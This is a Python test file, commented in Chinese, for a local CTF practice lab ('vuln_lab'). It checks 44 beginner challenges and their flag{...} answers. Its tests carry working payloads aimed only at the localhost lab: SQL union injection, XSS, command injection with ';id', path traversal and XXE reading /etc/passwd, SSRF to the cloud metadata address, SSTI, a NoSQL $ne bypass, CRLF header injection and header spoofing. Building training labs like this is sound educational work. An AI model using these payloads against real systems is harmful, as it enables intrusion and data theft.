#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""test_r29_lab.py — 第 29 轮（v1.0.0）：本地靶场 vuln_lab 新手村化（44 关、flag{...}、入门/简单/进阶）行为测试。

起真实 vuln_lab 子进程（随机端口），验证：
  * 首页列出关卡与提示、/challenges JSON 44 关且不泄露任何 flag；
  * 20 个 easy 新手关按提示解法都能拿到各自 flag（信息泄露 7 / 逻辑与权限 7 / 编码与弱口令 6）；
  * 旧 /vuln/* 注入靶位仍可用（union 回显新 flag、xss/cmd/path/ssrf/ssti/nosql/xxe/crlf 等）；
  * 源码里 flag 字面量格式统一 flag{...}（无旧 ISCTF{）、关卡数 44、flag 互不重复；
  * lab_patrol 默认 9 端点巡检对新手村化后的靶场仍全绿。
"""
import codecs
import http.client
import json
import os
import re
import socket
import subprocess
import sys
import tempfile
import time
import urllib.parse
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
LAB = os.path.join(ROOT, "scripts", "web", "lab", "vuln_lab.py")
AUTO = os.path.join(ROOT, "scripts", "automation")
TMP = tempfile.mkdtemp(prefix="ctfkit-r29-lab-")


def free_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


PORT = free_port()
BASE = "http://127.0.0.1:%d" % PORT
proc = subprocess.Popen([sys.executable, LAB, "--port", str(PORT)], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                        text=True, encoding="utf-8", errors="replace")
_t0 = time.time()
while time.time() - _t0 < 15:
    try:
        with urllib.request.urlopen(BASE + "/", timeout=1) as r:
            r.read()
        break
    except Exception:
        time.sleep(0.2)
else:
    proc.kill()
    raise RuntimeError("vuln_lab 启动超时")


def fetch(path, headers=None, follow=True, data=None, method=None):
    req = urllib.request.Request(BASE + path, headers=headers or {}, data=data, method=method)
    opener = urllib.request.build_opener() if follow else urllib.request.build_opener(NoRedirect())
    try:
        with opener.open(req, timeout=5) as r:
            return r.status, dict(r.headers.items()), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers.items()), e.read().decode("utf-8", "replace")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def hget(headers, name):
    for k, v in headers.items():
        if k.lower() == name.lower():
            return v
    return ""


def run_json(script, *args, expect=0, timeout=60):
    cmd = [sys.executable, os.path.join(AUTO, script)] + list(args) + ["--json"]
    p = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=timeout, cwd=ROOT)
    assert p.returncode == expect, (script, args, p.returncode, p.stdout[-400:], p.stderr[-400:])
    j = json.loads(p.stdout)
    return j


# ── 首页 / 关卡表 ────────────────────────────────────────────────────────────
def test_lab_homepage_and_challenges_no_flag_leak():
    st, hd, body = fetch("/")
    assert st == 200 and "CTF 新手村靶场" in body and "共 <b>44</b> 个关卡" in body, body[:300]
    for kw in ("SQL 注入", "信息泄露", "编码与弱口令", "逻辑与权限", "/easy/robots.txt" if False else "/robots.txt", "/easy/base64", "/easy/idor?uid=1"):
        assert kw in body, kw
    assert "X-Lab" in hget(hd, "X-Lab") or hget(hd, "X-Lab") == "vuln", hd
    st2, hd2, cbody = fetch("/challenges")
    assert st2 == 200 and "application/json" in hget(hd2, "Content-Type"), hd2
    j = json.loads(cbody)
    assert j["lab"] == "VulnLab" and j["version"] == "1.1" and j["count"] == 44 and len(j["challenges"]) == 44, j["count"]
    cats = {c["category"] for c in j["challenges"]}
    assert {"SQL 注入", "注入与绕过", "信息泄露", "编码与弱口令", "逻辑与权限"} <= cats, cats
    diffs = {c["difficulty"] for c in j["challenges"]}
    assert {"入门", "简单", "进阶"} <= diffs, diffs
    for c in j["challenges"]:
        assert c["id"] and c["title"] and c["path"] and c["hint"], c
    # 不变量：首页与关卡表绝不泄露 flag
    assert "flag{" not in body and "flag{" not in cbody, "关卡表/首页不应包含 flag 答案"


# ── easy：信息泄露（7） ──────────────────────────────────────────────────────
def test_easy_info_leak_challenges():
    st, hd, body = fetch("/robots.txt")
    assert st == 200 and "Disallow: /easy/hidden-admin" in body, body
    assert "flag{robots_txt_is_easy}" in fetch("/easy/hidden-admin")[2]
    # 响应头
    st, hd, body = fetch("/easy/headers")
    assert st == 200 and hget(hd, "X-Flag") == "flag{look_at_headers}", hd
    assert "flag{" not in body
    # HTML 注释
    body = fetch("/easy/comment")[2]
    assert "<!-- flag{html_comment_hidden} -->" in body, body
    # 源码泄露：默认没有，?source=1 才有
    assert "flag{" not in fetch("/easy/source")[2]
    assert "flag{source_leak}" in fetch("/easy/source?source=1")[2]
    # 备份文件
    assert "flag{backup_file_leak}" in fetch("/easy/backup.txt")[2]
    # JS 文件
    page = fetch("/easy/js")[2]
    assert "/easy/app.js" in page and "flag{" not in page, page
    assert "flag{js_file_leak}" in fetch("/easy/app.js")[2]
    # API debug 字段
    j0 = json.loads(fetch("/easy/api/user")[2])
    assert j0["user"] == "guest" and "flag" not in j0 and "debug" not in j0, j0
    j1 = json.loads(fetch("/easy/api/user?debug=1")[2])
    assert j1["debug"] is True and j1["flag"] == "flag{api_json_debug}", j1


# ── easy：逻辑与权限（7） ────────────────────────────────────────────────────
def test_easy_logic_challenges():
    # Cookie
    st, hd, body = fetch("/easy/cookie")
    assert "admin=0" in hget(hd, "Set-Cookie") and "flag{" not in body, (hd, body)
    assert "flag{cookie_admin_1}" in fetch("/easy/cookie", headers={"Cookie": "admin=1"})[2]
    # IDOR
    assert "flag{" not in fetch("/easy/idor?uid=1")[2]
    assert "flag{idor_uid_0}" in fetch("/easy/idor?uid=0")[2]
    # WAF 大小写绕过：小写 flag 被拦截，大写 FLAG 拿到 flag
    b1 = fetch("/easy/waf?q=flag")[2]
    assert "WAF" in b1 and "flag{" not in b1, b1
    assert "flag{case_bypass_waf}" in fetch("/easy/waf?q=FLAG")[2]
    # 伪造 X-Forwarded-For
    assert "flag{" not in fetch("/easy/params")[2]
    assert "flag{header_spoof_local}" in fetch("/easy/params", headers={"X-Forwarded-For": "127.0.0.1"})[2]
    # User-Agent
    assert "flag{" not in fetch("/easy/ua")[2]
    assert "flag{user_agent_check}" in fetch("/easy/ua", headers={"User-Agent": "CTFbot/1.0"})[2]
    # 请求方法
    st, hd, body = fetch("/easy/method")
    assert "flag{" not in body and "POST" in body, body
    st2, hd2, body2 = fetch("/easy/method", data=b"", method="POST")
    assert st2 == 200 and "flag{try_post_method}" in body2, (st2, body2)
    # 跟随跳转：不跟随时 302 Location，跟随时到终点拿 flag
    st3, hd3, body3 = fetch("/easy/redirect", follow=False)
    assert st3 == 302 and hget(hd3, "Location") == "/easy/final-flag", (st3, hd3)
    assert "flag{follow_redirect}" in fetch("/easy/redirect")[2]


# ── easy：编码与弱口令（6） ──────────────────────────────────────────────────
def test_easy_encoding_and_weakpass_challenges():
    b = fetch("/easy/base64")[2]
    m = re.search(r">([A-Za-z0-9+/=]{12,})<", b)
    assert m and "flag{" not in b, b
    import base64
    assert base64.b64decode(m.group(1)).decode() == "flag{base64_is_easy}"
    r = fetch("/easy/rot13")[2]
    m2 = re.search(r"<p>(synt\{[a-z0-9_]+\})</p>", r)
    assert m2 and "flag{" not in r, r
    assert codecs.decode(m2.group(1), "rot13") == "flag{rot13_is_easy}"
    u = fetch("/easy/urlencode")[2]
    m3 = re.search(r"<code>([^<]*%[^<]*)</code>", u)
    assert m3 and urllib.parse.unquote(m3.group(1)) == "flag{url_encode_is_easy}", u
    h = fetch("/easy/hex")[2]
    m4 = re.search(r"<code>([0-9a-f]{20,})</code>", h)
    assert m4 and bytes.fromhex(m4.group(1)).decode() == "flag{hex_encode_is_easy}", h
    md = fetch("/easy/md5")[2]
    assert "5f4dcc3b5aa765d61d8327deb882cf99" in md and "flag{" not in md, md
    assert "flag{md5_is_password}" in fetch("/easy/md5?pass=password")[2]
    wp = fetch("/easy/weakpass")[2]
    assert "flag{" not in wp, wp
    assert "flag{weak_password_admin}" in fetch("/easy/weakpass?pass=123456")[2]
    assert "flag{weak_password_admin}" in fetch("/easy/weakpass?pass=admin123")[2]


# ── 旧 /vuln/* 兼容 & flag 新格式 ────────────────────────────────────────────
def test_old_injection_lab_still_works():
    b = fetch("/vuln/get?id=1")[2]
    assert "admin" in b and "<table" in b, b[:200]
    u = fetch("/vuln/get?id=" + urllib.parse.quote("1 union select 1,2,(select value from secrets where name='relic') --"))[2]
    assert "flag{l4b_r3l1c_b0x_2077}" in u, u[:400]
    assert "<script>alert(1)</script>" in fetch("/vuln/xss?q=" + urllib.parse.quote("<script>alert(1)</script>"))[2]
    assert "uid=33" in fetch("/vuln/cmd?host=" + urllib.parse.quote("127.0.0.1;id"))[2]
    assert "root:x:0:0" in fetch("/vuln/path?file=" + urllib.parse.quote("../../etc/passwd"))[2]
    assert "ami-id" in fetch("/vuln/ssrf?url=" + urllib.parse.quote("http://169.254.169.254/latest/meta-data/"))[2]
    assert "49" in fetch("/vuln/ssti?name=" + urllib.parse.quote("{{7*7}}"))[2]
    assert "root:x:0:0" in fetch("/vuln/xxe", data=b'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>', method="POST")[2]
    # NoSQL 绕过
    n = fetch("/vuln/nosql?user=" + urllib.parse.quote("[$ne]=1"))[2]
    assert json.loads(n)["login"] is True, n
    # CRLF：注入响应头（不跟随 302，直接用 http.client 看原始头）
    c = http.client.HTTPConnection("127.0.0.1", PORT, timeout=5)
    c.request("GET", "/vuln/crlf?next=" + urllib.parse.quote("/%0d%0aX-Injected: W7XK"))
    r = c.getresponse()
    assert r.status == 302 and r.getheader("X-Injected") == "W7XK", (r.status, r.getheaders())
    r.read(); c.close()
    # POST 表单 / JSON
    f = fetch("/vuln/post", data=b"id=1", method="POST")
    st, hd, bd = f
    assert st == 200 and "admin" in bd, bd[:200]


# ── 不变量：flag 字面量唯一、格式统一、只在源码里 ──────────────────────────────
def test_lab_flag_invariants_in_source():
    src = open(LAB, encoding="utf-8").read()
    assert "ISCTF{" not in src, "旧 flag 前缀应统一成 flag{...}"
    flags = re.findall(r"flag\{[a-z0-9_]+\}", src)
    assert len(flags) == len(set(flags)), "flag 不应重复: %r" % [f for f in flags if flags.count(f) > 1]
    # 源码里的字面量 flag：4 个旧注入库 + 16 个明文 easy 关 + 9 个第 30 轮阶段 2 Boss flag = 29
    # （另 4 个编码关 base64/rot13/urlencode/hex 只在编码文本里出现，运行时才解出）
    assert len(flags) == 29, (len(flags), flags)
    for f in ("flag{robots_txt_is_easy}", "flag{look_at_headers}", "flag{cookie_admin_1}", "flag{case_bypass_waf}",
              "flag{md5_is_password}", "flag{weak_password_admin}", "flag{follow_redirect}", "flag{api_json_debug}",
              "flag{l4b_union_1s_e4sy}", "flag{l4b_r3l1c_b0x_2077}",
              "flag{s2_sql_boss_box}", "flag{s2_nosql_regex_drawer}", "flag{s2_xss_cookie_heist}",
              "flag{s2_cmd_cat_flag}", "flag{s2_path_root_flag}", "flag{s2_ssrf_iam_creds}",
              "flag{s2_ssti_global_flag}", "flag{s2_crlf_boss_header}", "flag{s2_xxe_root_flag}"):
        assert f in flags, f
    for enc in ("flag{base64_is_easy}", "flag{rot13_is_easy}", "flag{url_encode_is_easy}", "flag{hex_encode_is_easy}"):
        assert enc not in src, "编码关答案不应以明文出现在源码/页面里: " + enc
    # easy 关卡页面提示里不应直接出现自己的 flag（flag 只在源码字面量、不在 render_index/关卡表）
    assert "flag{robots_txt_is_easy}" not in fetch("/")[2]


# ── lab_patrol 默认路径仍全绿 ─────────────────────────────────────────────────
def test_lab_patrol_default_paths_still_green():
    j = run_json("lab_patrol.py", "--base", BASE, "--timeout", "4")
    assert j["ok"] is True and j["total"] == 9 and j["ok_count"] == 9, j
    assert all(c["status"] == 200 for c in j["checks"]), j["checks"]


def main():
    tests = [(k, v) for k, v in sorted(globals().items()) if k.startswith("test_") and callable(v)]
    passed, failed = 0, []
    for name, fn in tests:
        try:
            fn(); passed += 1; print("PASS  %s" % name)
        except Exception as e:
            failed.append((name, e)); print("FAIL  %s\n      %s: %s" % (name, type(e).__name__, e))
    print("\n%d passed, %d failed / %d total" % (passed, len(failed), len(tests)))
    return 1 if failed else 0


if __name__ == "__main__":
    try:
        code = main()
    finally:
        try:
            proc.terminate()
            proc.wait(timeout=3)
        except Exception:
            proc.kill()
    sys.exit(code)